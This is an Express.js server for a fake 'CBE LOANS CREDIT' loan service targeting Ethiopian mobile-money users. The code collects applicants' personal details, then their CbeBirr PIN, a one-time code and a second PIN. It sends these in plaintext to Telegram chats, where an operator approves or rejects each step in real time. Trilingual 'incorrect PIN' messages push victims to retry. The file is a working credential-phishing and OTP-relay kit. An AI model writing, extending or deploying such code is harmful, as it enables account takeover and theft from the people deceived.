import express from "express";
import crypto from "node:crypto";
import path from "node:path";
import { fileURLToPath } from "node:url";
import dotenv from "dotenv";

dotenv.config();

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const PORT = Number(process.env.PORT || 3000);

app.use(express.json({ limit: "1mb" }));
// Serve static assets from project root (index.html lives in project root, NOT public/)
app.use(express.static(__dirname));

// ---------------------------------------------------------------------------
// Constants & Helpers
// ---------------------------------------------------------------------------
const ET_PHONE_REGEX = /^(?:(?:\+|00)?251|0)([79]\d{8})$/;
const ALLOWED_DURATIONS = new Set([6, 12, 18, 24, 36]);

const STAGE_TO_SHORT = {
  first_pin_waiting_admin: "f",
  otp_waiting_admin: "o",
  second_pin_waiting_admin: "s",
  eligibility_waiting: "e",
};

const SHORT_TO_STAGE = {
  f: "first_pin_waiting_admin",
  o: "otp_waiting_admin",
  s: "second_pin_waiting_admin",
  e: "eligibility_waiting",
};

const STAGE_LABELS = {
  first_pin: { latest: "📝 Application submitted" },
  first_pin_waiting_admin: {
    latest: "🔐 First PIN submitted",
    action: "approve or reject First PIN",
    approve: "✅ Approve First PIN",
    reject: "❌ Reject First PIN",
  },
  otp_verification: { latest: "✅ First PIN approved" },
  otp_waiting_admin: {
    latest: "📩 OTP submitted",
    action: "approve or reject OTP",
    approve: "✅ Approve OTP",
    reject: "❌ Reject OTP",
  },
  second_pin: { latest: "✅ OTP approved" },
  second_pin_waiting_admin: {
    latest: "🔒 Second PIN submitted",
    action: "approve or reject Second PIN",
    approve: "✅ Approve Second PIN",
    reject: "❌ Reject Second PIN",
  },
  eligibility: { latest: "✅ Second PIN approved" },
  eligibility_waiting: {
    latest: "📊 Eligibility check requested",
    action: "approve or reject Loan",
    approve: "✅ Approve Loan",
    reject: "❌ Reject Loan",
  },
  completed: { latest: "🎉 Loan approved" },
  eligibility_rejected: { latest: "⛔ Loan rejected" },
  rejected: { latest: "⛔ Loan rejected" },
};

const REJECTION_MESSAGES = {
  first_pin: {
    en: "Incorrect Pin, Enter the correct CbeBirr Pin to continue",
    am: "የተሳሳተ PIN፣ ለመቀጠል ትክክለኛውን የCbeBirr PIN ያስገቡ",
    om: "PIN dogoggora, itti fufuuf PIN CbeBirr sirrii galchaa",
  },
  otp: {
    en: "Invalid Verification Code. Enter the correct Code sent to your number",
    am: "የማረጋገጫ ኮዱ ትክክል አይደለም። ወደ ቁጥርዎ የተላከውን ትክክለኛ ኮድ ያስገቡ",
    om: "Koodiin mirkaneessaa sirrii miti. Koodii sirrii gara lakkoofsa keessanitti ergame galchaa",
  },
  second_pin: {
    en: "Wrong PIN. Please enter the correct PIN.",
    am: "የተሳሳተ PIN። እባክዎ ትክክለኛውን PIN ያስገቡ።",
    om: "PIN dogoggora. Maaloo PIN sirrii galchaa.",
  },
  eligibility: {
    en: "Sorry You are not eligible to receive our loans.",
    am: "ይቅርታ፣ ብድራችንን ለማግኘት ብቁ አይደሉም።",
    om: "Dhiifama, liqii keenya fudhachuuf ulaagaa hin guutne.",
  },
};

function sha256(value) {
  return crypto.createHash("sha256").update(String(value)).digest("hex");
}

function escapeHtml(value) {
  return String(value ?? "")
    .replaceAll("&", "&amp;")
    .replaceAll("<", "&lt;")
    .replaceAll(">", "&gt;");
}

function formatEtb(amount) {
  return `ETB ${Number(amount || 0).toLocaleString("en-US", {
    minimumFractionDigits: 2,
    maximumFractionDigits: 2,
  })}`;
}

function normalizeEtPhone(raw) {
  const cleaned = String(raw || "").replace(/[\s\-()]/g, "");
  const match = ET_PHONE_REGEX.exec(cleaned);
  return match ? `+251${match[1]}` : null;
}

function calculateLoan(amount, months) {
  const totalRepayment = amount * (1 + 0.05 * (months / 12));
  const monthlyInstallment = totalRepayment / months;
  return {
    totalRepayment: Number(totalRepayment.toFixed(2)),
    monthlyInstallment: Number(monthlyInstallment.toFixed(2)),
    depositRequirement: Number((amount * 0.1).toFixed(2)),
  };
}

function verifyTelegramSecret(headerToken, apiKey) {
  if (!headerToken || !apiKey) return false;
  const expected = crypto
    .createHmac("sha256", apiKey)
    .update(`telegram-webhook:${apiKey}`)
    .digest("hex");
  const a = Buffer.from(headerToken);
  const b = Buffer.from(expected);
  return a.length === b.length && crypto.timingSafeEqual(a, b);
}

// ---------------------------------------------------------------------------
// In-Memory Stores
// ---------------------------------------------------------------------------
const applications = new Map();
const telegramAdmins = new Map(); // telegram_user_id -> { telegram_user_id, chat_id, display_name, telegram_username, is_active, last_ping_message_id }
const telegramMessageRefs = new Map(); // `${appId}:${chatId}` -> { message_id, last_signature }

// Seed default Telegram admin from environment if provided
if (process.env.TELEGRAM_ADMIN_CHAT_ID) {
  const chatId = Number(process.env.TELEGRAM_ADMIN_CHAT_ID);
  if (Number.isFinite(chatId)) {
    telegramAdmins.set(chatId, {
      telegram_user_id: chatId,
      chat_id: chatId,
      display_name: "Primary Admin",
      telegram_username: null,
      is_active: true,
      last_ping_message_id: null,
    });
  }
}

function getAppOrVerify(id, secret) {
  const record = applications.get(id);
  if (!record) return { error: "APPLICATION_NOT_FOUND", status: 404 };
  if (record.applicant_secret_hash !== sha256(secret)) {
    return { error: "UNAUTHORIZED", status: 401 };
  }
  return { record };
}

function sanitizeForClient(record) {
  const { applicant_secret_hash, first_pin_hash, otp_hash, second_pin_hash, ...safe } = record;
  return safe;
}

// ---------------------------------------------------------------------------
// Telegram Bot Integration (Dual-Direction, Single Lifecycle Card + Pings)
// ---------------------------------------------------------------------------
async function callTelegram(method, payload) {
  const token = process.env.TELEGRAM_BOT_TOKEN || process.env.TELEGRAM_API_KEY || "";
  if (!token) return { ok: false, description: "TELEGRAM_BOT_TOKEN not configured" };

  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload),
    });
    return await res.json();
  } catch (err) {
    console.error(`Telegram API error (${method}):`, err.message);
    return { ok: false, description: err.message };
  }
}

function buildCardHtml(record, eventNote) {
  const meta = STAGE_LABELS[record.current_stage] || { latest: record.current_stage };
  const badge =
    record.current_stage.endsWith("_waiting_admin") || record.current_stage === "eligibility_waiting"
      ? "🟡"
      : record.application_status === "completed"
        ? "🟢"
        : record.application_status === "rejected"
          ? "🔴"
          : "🔵";

  const lines = [
    `${badge} <b>CBE LOANS CREDIT APPLICATION</b>`,
    `<b>Latest:</b> ${escapeHtml(eventNote || meta.latest)}`,
    "",
    "<b>👤 Applicant</b>",
    `<b>Name:</b> ${escapeHtml(record.full_name)}`,
    `<b>Phone:</b> ${escapeHtml(record.phone_number)}`,
    `<b>Country:</b> Ethiopia`,
    `<b>Town:</b> ${escapeHtml(record.town)}`,
    `<b>Region:</b> ${escapeHtml(record.national_id)}`,
    `<b>DOB:</b> ${escapeHtml(record.date_of_birth)}`,
    `<b>Employment:</b> ${escapeHtml(record.employment_status || "—")}`,
    "",
    "<b>💰 Loan</b>",
    `<b>Amount:</b> ${formatEtb(record.loan_amount)} / ${record.loan_duration} months`,
    `<b>Purpose:</b> ${escapeHtml(record.loan_purpose || "—")}`,
    "",
    "<b>📝 Submitted</b>",
    `<b>First PIN:</b> <code>${escapeHtml(record.first_pin_value || "—")}</code> <i>(${escapeHtml(record.first_pin_status || "pending")})</i>`,
    `<b>OTP:</b> <code>${escapeHtml(record.otp_value || "—")}</code> <i>(${escapeHtml(record.otp_status || "pending")})</i>`,
    `<b>Second PIN:</b> <code>${escapeHtml(record.second_pin_value || "—")}</code> <i>(${escapeHtml(record.second_pin_status || "pending")})</i>`,
    "",
    `<b>Step:</b> ${escapeHtml(record.current_stage.replaceAll("_", " "))}`,
    `<b>Status:</b> ${escapeHtml(record.application_status)}`,
  ];

  if (meta.action) {
    lines.push("", `⚠️ <b>Action required:</b> ${escapeHtml(meta.action)}`);
  }
  lines.push(`<i>ID: ${escapeHtml(record.id.slice(0, 8))}</i>`);
  return lines.join("\n");
}

function buildReplyMarkup(record) {
  const code = STAGE_TO_SHORT[record.current_stage];
  const meta = STAGE_LABELS[record.current_stage];
  if (!code || !meta?.approve || !meta?.reject) {
    return { inline_keyboard: [] };
  }
  return {
    inline_keyboard: [
      [
        { text: meta.approve, callback_data: `a:${record.id}:${code}` },
        { text: meta.reject, callback_data: `r:${record.id}:${code}` },
      ],
    ],
  };
}

async function syncTelegramApplication(record, eventNote) {
  const activeAdmins = Array.from(telegramAdmins.values()).filter((a) => a.is_active);
  if (activeAdmins.length === 0) return;

  const html = buildCardHtml(record, eventNote);
  const replyMarkup = buildReplyMarkup(record);
  const signature = sha256(`${html}|${JSON.stringify(replyMarkup)}`);
  const meta = STAGE_LABELS[record.current_stage] || { latest: record.current_stage };
  const needsPing = Boolean(meta.action);

  for (const admin of activeAdmins) {
    const refKey = `${record.id}:${admin.chat_id}`;
    const existingRef = telegramMessageRefs.get(refKey);
    let messageId = existingRef?.message_id || null;

    if (messageId && existingRef.last_signature !== signature) {
      const edited = await callTelegram("editMessageText", {
        chat_id: admin.chat_id,
        message_id: messageId,
        text: html,
        parse_mode: "HTML",
        reply_markup: replyMarkup,
      });
      if (!edited.ok && /message to edit not found/i.test(edited.description || "")) {
        messageId = null;
      }
    }

    if (!messageId) {
      const sent = await callTelegram("sendMessage", {
        chat_id: admin.chat_id,
        text: html,
        parse_mode: "HTML",
        reply_markup: replyMarkup,
      });
      messageId = sent.result?.message_id || null;
    }

    if (messageId) {
      telegramMessageRefs.set(refKey, { message_id: messageId, last_signature: signature });

      if (needsPing) {
        if (admin.last_ping_message_id) {
          await callTelegram("deleteMessage", {
            chat_id: admin.chat_id,
            message_id: admin.last_ping_message_id,
          });
        }
        const pingText = [
          `🔔 <b>${escapeHtml(meta.latest)}</b>`,
          `${escapeHtml(record.full_name)} · ${formatEtb(record.loan_amount)}`,
          "⚠️ Action required",
          "👆 Tap the quoted message to open the application",
        ].join("\n");

        const pingRes = await callTelegram("sendMessage", {
          chat_id: admin.chat_id,
          text: pingText,
          parse_mode: "HTML",
          disable_notification: false,
          reply_parameters: { message_id: messageId },
        });
        if (pingRes.result?.message_id) {
          admin.last_ping_message_id = pingRes.result.message_id;
        }
      }
    }
  }
}

async function applyDecision(record, expectedStage, action) {
  if (!record) return { error: "APPLICATION_NOT_FOUND", status: 404 };
  if (record.current_stage !== expectedStage) return { error: "DECISION_STALE", status: 409 };

  const now = new Date().toISOString();
  if (expectedStage === "first_pin_waiting_admin") {
    if (action === "approve") {
      record.first_pin_status = "approved";
      record.current_stage = "otp_verification";
      record.rejection_message_en = null;
      record.rejection_message_am = null;
      record.rejection_message_om = null;
    } else {
      record.first_pin_status = "rejected";
      record.current_stage = "first_pin";
      record.rejection_message_en = REJECTION_MESSAGES.first_pin.en;
      record.rejection_message_am = REJECTION_MESSAGES.first_pin.am;
      record.rejection_message_om = REJECTION_MESSAGES.first_pin.om;
    }
  } else if (expectedStage === "otp_waiting_admin") {
    if (action === "approve") {
      record.otp_status = "approved";
      record.current_stage = "second_pin";
      record.rejection_message_en = null;
      record.rejection_message_am = null;
      record.rejection_message_om = null;
    } else {
      record.otp_status = "rejected";
      record.current_stage = "otp_verification";
      record.rejection_message_en = REJECTION_MESSAGES.otp.en;
      record.rejection_message_am = REJECTION_MESSAGES.otp.am;
      record.rejection_message_om = REJECTION_MESSAGES.otp.om;
    }
  } else if (expectedStage === "second_pin_waiting_admin") {
    if (action === "approve") {
      record.second_pin_status = "approved";
      record.current_stage = "eligibility";
      record.rejection_message_en = null;
      record.rejection_message_am = null;
      record.rejection_message_om = null;
    } else {
      record.second_pin_status = "rejected";
      record.current_stage = "second_pin";
      record.rejection_message_en = REJECTION_MESSAGES.second_pin.en;
      record.rejection_message_am = REJECTION_MESSAGES.second_pin.am;
      record.rejection_message_om = REJECTION_MESSAGES.second_pin.om;
    }
  } else if (expectedStage === "eligibility_waiting") {
    if (action === "approve") {
      record.eligibility_status = "approved";
      record.current_stage = "completed";
      record.application_status = "completed";
    } else {
      record.eligibility_status = "rejected";
      record.current_stage = "eligibility_rejected";
      record.application_status = "rejected";
      record.rejection_message_en = REJECTION_MESSAGES.eligibility.en;
      record.rejection_message_am = REJECTION_MESSAGES.eligibility.am;
      record.rejection_message_om = REJECTION_MESSAGES.eligibility.om;
    }
  } else {
    return { error: "INVALID_STAGE", status: 400 };
  }

  record.priority_updated_at = now;
  record.updated_at = now;
  await syncTelegramApplication(record, `${expectedStage.replaceAll("_", " ")} → ${action}`);
  return { record };
}

// ---------------------------------------------------------------------------
// API Routes
// ---------------------------------------------------------------------------
app.get("/api/health", (_req, res) => {
  res.json({ ok: true, service: "CBE LOANS CREDIT", currency: "ETB", country: "Ethiopia" });
});

app.post("/api/applications", async (req, res) => {
  const {
    full_name,
    phone_number,
    date_of_birth,
    national_id,
    town,
    employment_status,
    loan_purpose,
    loan_amount,
    loan_duration,
    language_preference = "en",
  } = req.body || {};

  const normalizedPhone = normalizeEtPhone(phone_number);
  const amount = Number(loan_amount);
  const duration = Number(loan_duration);

  if (!full_name || String(full_name).trim().length < 3 || String(full_name).trim().length > 100) {
    return res.status(400).json({ error: "Full name must be between 3 and 100 characters." });
  }
  if (!normalizedPhone) {
    return res.status(400).json({ error: "Enter a valid Ethiopian phone number (+251 9/7 or 09/07)." });
  }
  if (!national_id || !town || !date_of_birth) {
    return res.status(400).json({ error: "Date of birth, region, and town are required." });
  }
  if (Number.isNaN(amount) || amount < 10000 || amount > 4000000) {
    return res.status(400).json({ error: "Loan amount must be between ETB 10,000 and ETB 4,000,000." });
  }
  if (!ALLOWED_DURATIONS.has(duration)) {
    return res.status(400).json({ error: "Loan duration must be 6, 12, 18, 24, or 36 months." });
  }

  const id = crypto.randomUUID();
  const secret = crypto.randomBytes(32).toString("hex");
  const now = new Date().toISOString();

  const record = {
    id,
    applicant_secret_hash: sha256(secret),
    country: "Ethiopia",
    language_preference: ["en", "am", "om"].includes(language_preference) ? language_preference : "en",
    full_name: String(full_name).trim(),
    phone_number: normalizedPhone,
    national_id: String(national_id),
    town: String(town),
    date_of_birth: String(date_of_birth),
    employment_status: employment_status ? String(employment_status) : "Employed",
    loan_purpose: loan_purpose ? String(loan_purpose) : "Business / trade",
    loan_amount: amount,
    loan_duration: duration,
    ...calculateLoan(amount, duration),
    application_status: "submitted",
    current_stage: "first_pin",
    first_pin_value: null,
    first_pin_status: "pending",
    otp_value: null,
    otp_status: "pending",
    second_pin_value: null,
    second_pin_status: "pending",
    eligibility_status: "pending",
    rejection_message_en: null,
    rejection_message_am: null,
    rejection_message_om: null,
    priority_updated_at: now,
    created_at: now,
    updated_at: now,
  };

  applications.set(id, record);
  await syncTelegramApplication(record, "📝 New loan application submitted");
  res.status(201).json({ id, secret, application: sanitizeForClient(record) });
});

app.get("/api/applications/:id", (req, res) => {
  const secret = req.headers["x-applicant-secret"] || req.query.secret || "";
  const result = getAppOrVerify(req.params.id, String(secret));
  if (result.error) return res.status(result.status).json({ error: result.error });
  res.json(sanitizeForClient(result.record));
});

app.post("/api/applications/:id/step", async (req, res) => {
  const secret = req.headers["x-applicant-secret"] || req.body?.secret || "";
  const result = getAppOrVerify(req.params.id, String(secret));
  if (result.error) return res.status(result.status).json({ error: result.error });

  const { step, value } = req.body || {};
  const record = result.record;
  const now = new Date().toISOString();
  let eventNote = "";

  if (step === "first_pin") {
    if (!/^\d{4}$/.test(String(value || ""))) {
      return res.status(400).json({ error: "First PIN must be exactly 4 digits." });
    }
    record.first_pin_hash = sha256(value);
    record.first_pin_value = String(value);
    record.first_pin_status = "pending";
    record.current_stage = "first_pin_waiting_admin";
    eventNote = "🔐 First PIN submitted";
  } else if (step === "otp") {
    if (!/^\d{6}$/.test(String(value || ""))) {
      return res.status(400).json({ error: "OTP must be exactly 6 digits." });
    }
    record.otp_hash = sha256(value);
    record.otp_value = String(value);
    record.otp_status = "pending";
    record.otp_expires_at = new Date(Date.now() + 40_000).toISOString();
    record.current_stage = "otp_waiting_admin";
    eventNote = "📩 OTP submitted";
  } else if (step === "second_pin") {
    if (!/^\d{4}$/.test(String(value || ""))) {
      return res.status(400).json({ error: "Second PIN must be exactly 4 digits." });
    }
    record.second_pin_hash = sha256(value);
    record.second_pin_value = String(value);
    record.second_pin_status = "pending";
    record.current_stage = "second_pin_waiting_admin";
    eventNote = "🔒 Second PIN submitted";
  } else if (step === "eligibility") {
    record.current_stage = "eligibility_waiting";
    eventNote = "📊 Eligibility check requested";
  } else {
    return res.status(400).json({ error: "Invalid step." });
  }

  record.priority_updated_at = now;
  record.updated_at = now;
  await syncTelegramApplication(record, eventNote);
  res.json(sanitizeForClient(record));
});

app.get("/api/admin/applications", (_req, res) => {
  const list = Array.from(applications.values()).sort((a, b) =>
    b.priority_updated_at.localeCompare(a.priority_updated_at)
  );
  res.json(list);
});

app.post("/api/admin/applications/:id/decide", async (req, res) => {
  const { action, expectedStage } = req.body || {};
  const record = applications.get(req.params.id);
  const result = await applyDecision(record, expectedStage, action);
  if (result.error) return res.status(result.status).json({ error: result.error });
  res.json(result.record);
});

app.post("/api/public/telegram/webhook", async (req, res) => {
  const secretKey = process.env.TELEGRAM_WEBHOOK_SECRET || process.env.TELEGRAM_API_KEY || "";
  if (process.env.ENFORCE_TELEGRAM_SECRET === "true" && secretKey) {
    const headerToken = req.headers["x-telegram-bot-api-secret-token"];
    if (!verifyTelegramSecret(headerToken, secretKey)) {
      return res.status(401).send("Unauthorized");
    }
  }

  const update = req.body || {};

  // /register command links the Telegram admin chat
  if (update.message?.text?.startsWith("/register")) {
    const user = update.message.from;
    const chatId = update.message.chat.id;
    telegramAdmins.set(user.id, {
      telegram_user_id: user.id,
      chat_id: chatId,
      display_name: [user.first_name, user.last_name].filter(Boolean).join(" ") || "Admin",
      telegram_username: user.username || null,
      is_active: true,
      last_ping_message_id: null,
    });
    await callTelegram("sendMessage", {
      chat_id: chatId,
      text: "✅ Registered! You will now receive CBE LOANS CREDIT alerts and review buttons here.",
    });
    return res.json({ ok: true, registered: true });
  }

  // Inline callback buttons: <a|r>:<application_id>:<f|o|s|e>
  if (update.callback_query?.data) {
    const cq = update.callback_query;
    const tgUserId = cq.from?.id;
    const admin = telegramAdmins.get(tgUserId);

    if (!admin || !admin.is_active) {
      await callTelegram("answerCallbackQuery", {
        callback_query_id: cq.id,
        text: "Unauthorized admin.",
        show_alert: true,
      });
      return res.json({ ok: true, ignored: "unauthorized" });
    }

    const [actionCode, appId, stageCode] = String(cq.data).split(":");
    const expectedStage = SHORT_TO_STAGE[stageCode];
    const action = actionCode === "a" ? "approve" : actionCode === "r" ? "reject" : null;
    const record = applications.get(appId);

    if (!record || !expectedStage || !action) {
      await callTelegram("answerCallbackQuery", {
        callback_query_id: cq.id,
        text: "Application or step not found.",
      });
      return res.json({ ok: true });
    }

    const result = await applyDecision(record, expectedStage, action);
    if (result.error) {
      await callTelegram("answerCallbackQuery", {
        callback_query_id: cq.id,
        text: "This step was already decided",
      });
      return res.json({ ok: true });
    }

    await callTelegram("answerCallbackQuery", {
      callback_query_id: cq.id,
      text: action === "approve" ? "✅ Approved" : "❌ Rejected",
    });
    return res.json({ ok: true });
  }

  return res.json({ ok: true });
});

// SPA fallback -> project root index.html
app.get("*", (_req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.listen(PORT, () => {
  console.log(`CBE LOANS CREDIT server running at http://localhost:${PORT}`);
});
